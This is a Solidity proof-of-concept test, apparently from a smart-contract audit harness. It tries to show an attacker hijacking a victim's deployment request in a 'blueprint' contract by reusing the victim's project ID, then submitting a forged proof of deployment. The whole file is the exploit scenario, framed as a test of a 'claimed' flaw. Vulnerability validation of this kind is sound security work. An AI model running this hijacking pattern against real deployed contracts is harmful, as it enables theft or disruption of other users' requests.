// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64proposal";
        string memory url = "https://example.com";

        // Victim creates a deployment request (normal use)
        vm.prank(victim);
        bytes32 victimReqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        // Attacker attempts to hijack via colliding request (claimed overflow path)
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequest(bytes32,string,string)",
                pid, proposal, url
            )
        );
        assertTrue(ok, "hijack failed");

        // Check if attacker became deployWorkerAddr for the victim request
        (, address worker) = blueprint.requestDeploymentStatus(victimReqId);
        assertEq(worker, attacker, "attacker not deployWorkerAddr");

        // Attacker submits forged proof against the victim request
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, victimReqId, "forged proof");

        assertEq(blueprint.getDeploymentProof(victimReqId), "forged proof", "proof not recorded");
    }
}
